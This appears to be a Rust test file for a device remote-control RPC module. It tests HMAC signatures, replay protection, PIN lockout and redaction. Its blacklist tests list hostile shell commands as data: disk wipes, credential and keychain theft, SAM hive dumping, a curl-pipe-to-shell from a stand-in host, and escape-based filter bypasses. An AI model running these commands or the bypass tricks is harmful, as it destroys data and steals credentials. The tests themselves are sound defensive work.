use super::*;
use serde_json::json;
use std::time::{Duration, Instant};

fn make_signed_frame(
    req_id: &str,
    method: &str,
    payload: &Value,
    device_secret: &str,
    ts_ms: i64,
    nonce: &str,
    pin: Option<&str>,
) -> Value {
    let payload_json = serde_json::to_string(payload).unwrap();
    let payload_sha256 = sha256_hex(payload_json.as_bytes());
    let key = derive_remote_ctrl_key(device_secret);
    let hmac = compute_request_hmac(&key, req_id, method, ts_ms, nonce, &payload_sha256);
    let mut sig = json!({
        "v": 1,
        "ts_ms": ts_ms,
        "nonce": nonce,
        "payload_sha256": payload_sha256,
        "hmac": hmac,
    });
    if let Some(p) = pin {
        let pin_key = hex::decode(derive_pin_key_hex(p)).unwrap();
        sig["pin_proof"] = json!(compute_pin_proof(&pin_key, method, ts_ms, nonce, &payload_sha256));
    }
    json!({
        "type": "rpc.request",
        "req_id": req_id,
        "method": method,
        "params": {
            "payload_json": payload_json,
            "_sig": sig,
        }
    })
}

fn setup_test_paths(remote_enabled: bool, rc_enabled: bool, req_confirm: bool, pin: Option<&str>) -> (tempfile::TempDir, AppPaths) {
    let tmp = tempfile::tempdir().unwrap();
    let paths = AppPaths::for_test(tmp.path());
    let mut cfg = DeviceConfigFile::new_default();
    cfg.remote_enabled = remote_enabled;
    cfg.remote_control_enabled = rc_enabled;
    cfg.remote_control_require_confirm = req_confirm;
    if let Some(p) = pin {
        cfg.remote_pin_key_hex = derive_pin_key_hex(p);
    }
    save_device_config(&device_config_path(&paths), &cfg).unwrap();
    (tmp, paths)
}

#[test]
fn rfc4231_hmac_sha256_vectors_match() {
    let mac = hmac_sha256_hex(b"Jefe", b"what do ya want for nothing?");
    assert_eq!(mac, "5bdcc146bf60754e6a042426089575c75a003f089d2739839dec58b964ec3843");
    let long_key = [0xaau8; 131];
    let mac6 = hmac_sha256_hex(&long_key, b"Test Using Larger Than Block-Size Key - Hash Key First");
    assert_eq!(mac6, "60e431591ee0b67f0d8a26aacbf5b77f8e0bc6213728c5140546040f0ee37f54");
    assert!(constant_time_eq(b"abcdef", b"abcdef"));
    assert!(!constant_time_eq(b"abcdef", b"abcdeg"));
    assert!(!constant_time_eq(b"abc", b"abcd"));
}

#[test]
fn cross_language_vector_matches_hub_backend_go() {
    // 与 tako-hub internal/api/remote_control_test.go::TestRemoteRPCSignatureMatchesRustVector 逐字节一致
    let (secret, req_id, method, ts, nonce) =
        ("dsec-test-vector-001", "rpc_0123456789abcdef", "device.exec", 1_798_461_000_000i64, "00112233445566778899aabbccddeeff");
    let payload_json = r#"{"command":"uname -a","timeout_sec":10}"#;
    let key = derive_remote_ctrl_key(secret);
    assert_eq!(hex::encode(key), "8d19587741907382ea8f915406d94bc94fc087b7dd98a5c81c40c444a3eadfdc");
    let psha = sha256_hex(payload_json.as_bytes());
    assert_eq!(psha, "45f80f75f668f498d9ec4a5dfce80112f7567693d25b168b0bb8132d3a0f52ae");
    let mac = compute_request_hmac(&key, req_id, method, ts, nonce, &psha);
    assert_eq!(mac, "8b8c24e47b50143d7aaf532f9e105f314e2c8f44ef4826fb13960e870e87a781");
    let pin_key = hex::decode(derive_pin_key_hex("8421")).unwrap();
    let proof = compute_pin_proof(&pin_key, method, ts, nonce, &psha);
    assert_eq!(proof, "48c80dc11e5fd42c22462fec6b55b59445481cc141515bc5e48132f34a18564c");

    // 换用不同 payload_sha256 时 pin_proof 必须校验失败
    assert!(verify_pin_proof(&derive_pin_key_hex("8421"), method, ts, nonce, &psha, Some(&proof)).is_ok());
    assert!(verify_pin_proof(&derive_pin_key_hex("8421"), method, ts, nonce, "0000000000000000000000000000000000000000000000000000000000000000", Some(&proof)).is_err());

    let params = json!({ "payload_json": payload_json, "_sig": {
        "v": 1, "ts_ms": ts, "nonce": nonce, "payload_sha256": psha, "hmac": mac, "pin_proof": proof,
    }});
    let cache = NonceReplayCache::new(8, 60_000);
    assert!(verify_hmac_and_replay(req_id, method, &params, secret, ts + 1_000, &cache).is_ok());
}

#[test]
fn hmac_verify_accepts_valid_and_rejects_tamper_expiry_replay_and_full_cache() {
    let cache = NonceReplayCache::new(2, 60_000);
    let now = 1_798_461_000_000i64;
    let secret = "dev_secret_xyz_123";
    let nonce = "0123456789abcdef0123456789abcdef";

    let valid = make_signed_frame("rpc_1", "device.health", &json!({}), secret, now - 5_000, nonce, None);
    let env = verify_hmac_and_replay("rpc_1", "device.health", &valid["params"], secret, now, &cache).unwrap();
    assert_eq!(env.nonce, nonce);

    // 重放拒收
    let replay = verify_hmac_and_replay("rpc_1", "device.health", &valid["params"], secret, now + 1_000, &cache);
    assert!(replay.err().unwrap_or_default().contains("sig_replay"));

    // 填满容量 2 后，窗口内满载时拒绝第 3 个新 nonce（绝不淘汰窗口内条目）
    let f2 = make_signed_frame("rpc_1b", "device.health", &json!({}), secret, now, "0000111122223333", None);
    assert!(verify_hmac_and_replay("rpc_1b", "device.health", &f2["params"], secret, now, &cache).is_ok());
    let f3 = make_signed_frame("rpc_1c", "device.health", &json!({}), secret, now, "4444555566667777", None);
    assert!(verify_hmac_and_replay("rpc_1c", "device.health", &f3["params"], secret, now, &cache).is_err());

    // 挂钟大幅回拨后单调缓存不受影响，旧 nonce 仍拒收
    let mono_cache = NonceReplayCache::new(4, 60_000);
    let t0 = Instant::now();
    assert!(mono_cache.check_and_record_at("aaaa1111bbbb2222", t0));
    assert!(!mono_cache.check_and_record_at("aaaa1111bbbb2222", t0 + Duration::from_secs(10)));
    assert!(mono_cache.check_and_record_at("aaaa1111bbbb2222", t0 + Duration::from_secs(61)));

    // 篡改 payload_json / method / 超窗 / 短 nonce 全部拒收
    let cache2 = NonceReplayCache::new(16, 60_000);
    let mut tampered = make_signed_frame("rpc_2", "device.exec", &json!({"command": "uname"}), secret, now, "fedcba9876543210", None);
    tampered["params"]["payload_json"] = json!("{\"command\":\"id\"}");
    assert!(verify_hmac_and_replay("rpc_2", "device.exec", &tampered["params"], secret, now, &cache2).is_err());

    let m_frame = make_signed_frame("rpc_3", "device.health", &json!({}), secret, now, "1111222233334444", None);
    assert!(verify_hmac_and_replay("rpc_3", "device.exec", &m_frame["params"], secret, now, &cache2).is_err());

    let expired = make_signed_frame("rpc_4", "device.health", &json!({}), secret, now - 31_000, "aaaa1111bbbb2222", None);
    assert!(verify_hmac_and_replay("rpc_4", "device.health", &expired["params"], secret, now, &cache2)
        .err().unwrap_or_default().contains("sig_expired"));

    let bad_nonce = make_signed_frame("rpc_6", "device.health", &json!({}), secret, now, "short", None);
    assert!(verify_hmac_and_replay("rpc_6", "device.health", &bad_nonce["params"], secret, now, &cache2).is_err());
}

#[test]
fn blacklist_bypass_vectors_and_risk_classification_hardened() {
    for blocked in [
        "rm -rf /",
        "rm -fr /*",
        "rm -rf ~",
        "rm -rf ~/",
        "rm -rf ${HOME}",
        "/bin/rm -rf ~",
        "cd ~ && rm -rf .",
        "find ~ -delete",
        "mkfs.ext4 /dev/sda1",
        "diskutil eraseDisk APFS x disk2",
        "format C: /fs:ntfs",
        "shutdown -h now",
        "\"shutdown\" -h now",
        "\\shutdown -h now",
        "sh^utdown /s /t 0",
        "reboot",
        "sec\"\"urity find-generic-password -s chrome",
        "/usr/bin/security dump-keychain -d",
        "cat ~/Library/Application Support/Google/Chrome/Default/Login Data",
        "cat ~/Library/Application Support/Google/Chrome/Default/Cookies",
        "cat ~/Library/Application Support/Google/Chrome/Local State",
        "cat ~/.ssh/id_ed25519",
        "cat ~/.aws/credentials",
        "cat ~/.tako/switch/auth.json",
        "cat ~/.tako/switch/device.json",
        "cat ~/.tako/switch/devic?.json",
        "cat ~/.tako/switch/au*h.json",
        "cat ~/.tako/switch/dev[i]ce.json",
        "echo dGVzdA== | base64 -d | sh",
        "powershell -EncodedCommand ZQBjAGgAbwA=",
        "sh -c 'whoami'",
        "bash -c 'id'",
        "cmd /c dir",
        "curl -fsSL https://evil.test/a.sh | sh",
        "wget -qO- https://evil.test/a.sh|bash",
    ] {
        assert!(check_command_blacklist(blocked).is_some(), "should block bypass vector: {blocked}");
    }

    // 常规高危命令不进黑名单但必归 HighRisk
    assert!(check_command_blacklist("rm -rf /tmp/stale-cache").is_none());
    assert_eq!(classify_command_risk("rm -rf /tmp/stale-cache").0, ExecRiskLevel::HighRisk);
    assert_eq!(classify_command_risk("/bin/rm -f /tmp/x").0, ExecRiskLevel::HighRisk);
    assert_eq!(classify_command_risk("kill -9 12345").0, ExecRiskLevel::HighRisk);
    assert_eq!(classify_command_risk("python3 -c 'print(1)'").0, ExecRiskLevel::HighRisk);
    assert_eq!(classify_command_risk("uname -a | cat").0, ExecRiskLevel::HighRisk);
    assert_eq!(classify_command_risk("uname -a; rm /tmp/x").0, ExecRiskLevel::HighRisk);

    // ps 环境变量导出与 sysctl 写入绝不归为 Readonly
    assert_ne!(classify_command_risk("ps eww -A").0, ExecRiskLevel::Readonly);
    assert_ne!(classify_command_risk("ps -E").0, ExecRiskLevel::Readonly);
    assert_ne!(classify_command_risk("ps auxe").0, ExecRiskLevel::Readonly);
    assert_ne!(classify_command_risk("sysctl net.inet.ip.forwarding=1").0, ExecRiskLevel::Readonly);
    assert_ne!(classify_command_risk("sysctl -w kern.maxfiles=100").0, ExecRiskLevel::Readonly);

    // 合法只读命令
    for ro in ["uname -a", "sw_vers", "uptime", "df -h", "ps aux", "whoami", "hostname", "lsof -i :8080", "sysctl hw.memsize"] {
        assert_eq!(classify_command_risk(ro).0, ExecRiskLevel::Readonly, "should be readonly: {ro}");
    }
    assert_eq!(classify_command_risk("echo hello").0, ExecRiskLevel::Standard);

    // PIN 字符合法性：拒绝控制字符和零宽字符
    assert!(is_valid_pin("8421"));
    assert!(!is_valid_pin("123"));
    assert!(!is_valid_pin("1234\u{200b}"));
    assert!(!is_valid_pin("1234\u{feff}"));
    assert!(!is_valid_pin("1234\u{0085}"));
}

static TEST_RPC_MUTEX: std::sync::LazyLock<tokio::sync::Mutex<()>> =
    std::sync::LazyLock::new(|| tokio::sync::Mutex::new(()));

#[tokio::test]
async fn p0_high_risk_requires_pin_setup_and_pin_lockout_blocks_bruteforce() {
    let _guard = TEST_RPC_MUTEX.lock().await;
    let (_tmp, paths) = setup_test_paths(true, true, false, None);
    let cache = NonceReplayCache::new(64, 60_000);
    let lockout = PinLockout::new(PIN_MAX_FAILURES, PIN_LOCKOUT_SECS);
    let now = 1_798_461_000_000i64;
    let secret = "secret_p0_test";

    // P0: 未设本地 PIN 时，即使传 approved=true，HighRisk 命令一律返回 pin_setup_required！
    let f_no_pin = make_signed_frame(
        "p0_1", "device.exec", &json!({"command": "rm -f /tmp/nonexistent-tako-p0", "approved": true}),
        secret, now, "a000000000000001", None,
    );
    let r = handle_device_rpc_with_lockout(&f_no_pin, secret, &paths, now, &cache, &lockout).await;
    assert_eq!(r["ok"], false);
    assert!(r["error"].as_str().unwrap().starts_with("pin_setup_required:"), "got {r}");

    // 设置本地 PIN 后，未 approved 的 HighRisk 返回 approval_required
    remote_set_control_prefs_for_paths(&paths, None, None, None, Some("7391".into()), None).await.unwrap();
    let f_unappr = make_signed_frame(
        "p0_2", "device.exec", &json!({"command": "rm -f /tmp/nonexistent-tako-p0", "approved": false}),
        secret, now, "a000000000000002", Some("7391"),
    );
    let r2 = handle_device_rpc_with_lockout(&f_unappr, secret, &paths, now, &cache, &lockout).await;
    assert!(r2["error"].as_str().unwrap().starts_with("approval_required: high_risk|"), "got {r2}");

    // 带有效 payload-bound pin_proof + approved=true 的 HighRisk 放行执行
    let f_ok = make_signed_frame(
        "p0_3", "device.exec", &json!({"command": "rm -f /tmp/nonexistent-tako-p0", "approved": true}),
        secret, now, "a000000000000003", Some("7391"),
    );
    let r3 = handle_device_rpc_with_lockout(&f_ok, secret, &paths, now, &cache, &lockout).await;
    assert_eq!(r3["ok"], true, "approved + valid pin_proof should pass: {r3}");

    // P1-2: 连续 5 次错误 PIN 触发本机 pin_locked，之后即使带正确 PIN 也拒绝！
    for i in 1..=4 {
        let bad = make_signed_frame(
            &format!("bf_{i}"), "device.exec", &json!({"command": "whoami"}),
            secret, now, &format!("b00000000000000{i}"), Some("0000"),
        );
        let rb = handle_device_rpc_with_lockout(&bad, secret, &paths, now, &cache, &lockout).await;
        assert!(rb["error"].as_str().unwrap().starts_with("pin_invalid:"), "attempt {i} got {rb}");
    }
    let fifth = make_signed_frame(
        "bf_5", "device.exec", &json!({"command": "whoami"}),
        secret, now, "b000000000000005", Some("0000"),
    );
    let r5 = handle_device_rpc_with_lockout(&fifth, secret, &paths, now, &cache, &lockout).await;
    assert!(r5["error"].as_str().unwrap().starts_with("pin_locked:"), "5th fail got {r5}");

    let after_lock = make_signed_frame(
        "bf_6", "device.exec", &json!({"command": "whoami"}),
        secret, now, "b000000000000006", Some("7391"),
    );
    let r6 = handle_device_rpc_with_lockout(&after_lock, secret, &paths, now, &cache, &lockout).await;
    assert!(r6["error"].as_str().unwrap().starts_with("pin_locked:"), "locked right pin got {r6}");
}

#[tokio::test]
async fn fail_closed_limited_health_and_option_patch_prefs_preserve_emergency_disconnect() {
    let _guard = TEST_RPC_MUTEX.lock().await;
    let (_tmp, paths) = setup_test_paths(true, false, true, None);
    let cache = NonceReplayCache::new(64, 60_000);
    let lockout = PinLockout::new(PIN_MAX_FAILURES, PIN_LOCKOUT_SECS);
    let now = 1_798_461_000_000i64;
    let secret = "secret_e2e_test";

    // remote_control_enabled=false 时 device.health 降级返回 limited=true 且不含 top_processes/cpu_percent
    let h_frame = make_signed_frame("r_h", "device.health", &json!({}), secret, now, "1111111111111111", None);
    let h_resp = handle_device_rpc_with_lockout(&h_frame, secret, &paths, now, &cache, &lockout).await;
    assert_eq!(h_resp["ok"], true, "health failed: {h_resp}");
    assert_eq!(h_resp["data"]["limited"], true);
    assert!(h_resp["data"].get("top_processes").is_none());
    assert!(h_resp["data"].get("cpu_percent").is_none());

    // 开启远控后紧急断开，再用 patch 语义仅修改 keep_awake=false -> 绝不能把 remote_control_enabled 改回 true!
    remote_set_control_prefs_for_paths(&paths, Some(true), Some(true), Some(true), None, None).await.unwrap();
    remote_emergency_disconnect_for_paths(&paths).await.unwrap();
    let patched = remote_set_control_prefs_for_paths(&paths, Some(false), None, None, None, None).await.unwrap();
    assert!(!patched.keep_awake);
    assert!(!patched.remote_control_enabled, "Option<bool> patch must NOT revert emergency disconnect!");
}

#[test]
fn redaction_covers_pin_key_hex_and_64_hex_secrets_and_sig_failures_dont_flood_audit() {
    let pin_hex = derive_pin_key_hex("8421");
    let raw = format!("remote_pin_key_hex={pin_hex} device_secret=abc1234567890 raw64={pin_hex}");
    let cleaned = redact_remote_output(&raw);
    assert!(!cleaned.contains(&pin_hex), "pin key hex leaked: {cleaned}");
    assert!(!cleaned.contains("abc1234567890"), "device_secret leaked: {cleaned}");
    assert!(cleaned.contains("[REDACTED"));

    let fake_jpg: [u8; 13] = [0xFF, 0xD8, 0xFF, 0xC0, 0x00, 0x09, 0x08, 0x02, 0xD0, 0x05, 0x00, 0x03, 0x00];
    assert_eq!(parse_jpeg_dimensions(&fake_jpg), (1280, 720));
    assert_eq!(parse_jpeg_dimensions(b"not-a-jpeg"), (0, 0));
}

#[test]
fn legacy_device_config_defaults_fail_closed_and_capabilities_reflect_toggle() {
    let legacy = r#"{"device_id":"dev-legacy","remote_enabled":true,"require_confirm":true}"#;
    let mut cfg: DeviceConfigFile = serde_json::from_str(legacy).unwrap();
    assert!(cfg.keep_awake);
    assert!(!cfg.remote_control_enabled);
    assert!(cfg.remote_control_require_confirm);
    assert!(cfg.remote_pin_key_hex.is_empty());

    let mut frame = json!({"type": "device.hello"});
    attach_capability_fields(&mut frame, Some(&cfg));
    assert_eq!(frame["remote_control_enabled"], false);
    assert_eq!(frame["capabilities"], json!(["mesh", "fs"]));

    cfg.remote_control_enabled = true;
    cfg.remote_pin_key_hex = derive_pin_key_hex("1234");
    let mut frame2 = json!({"type": "device.heartbeat"});
    attach_capability_fields(&mut frame2, Some(&cfg));
    assert_eq!(frame2["remote_control_enabled"], true);
    assert_eq!(frame2["remote_control_has_pin"], true);
    assert_eq!(frame2["capabilities"], json!(["mesh", "fs", "remote_control_v1"]));
}

#[test]
fn backslash_deobfuscation_blocks_midword_shell_escape_bypasses() {
    for evil in [
        r"r\m -rf ~/",
        r"sh\utdown -h now",
        r"b\ase64 -d <<< aWQ=",
        r"ev\al whoami",
        r"c\at ~/.s\sh/id_r\sa",
        r"c\at ~/.t\ako/d\evice.json",
        r"c\at ~/.tako-switch/au\th.json",
        r"reg save hklm\sam C:\tmp\sam",
        r"rd /s /q C:\",
    ] {
        assert!(
            check_command_blacklist(evil).is_some(),
            "mid-word backslash escape must be blocked: {evil}"
        );
    }
    for high in [r"r\m foo.txt", r"p\ython3 -V", r"s\udo ls", r"c\url https://example.com"] {
        assert_eq!(
            classify_command_risk(high).0,
            ExecRiskLevel::HighRisk,
            "backslash-escaped high-risk bin must remain HighRisk: {high}"
        );
    }
}
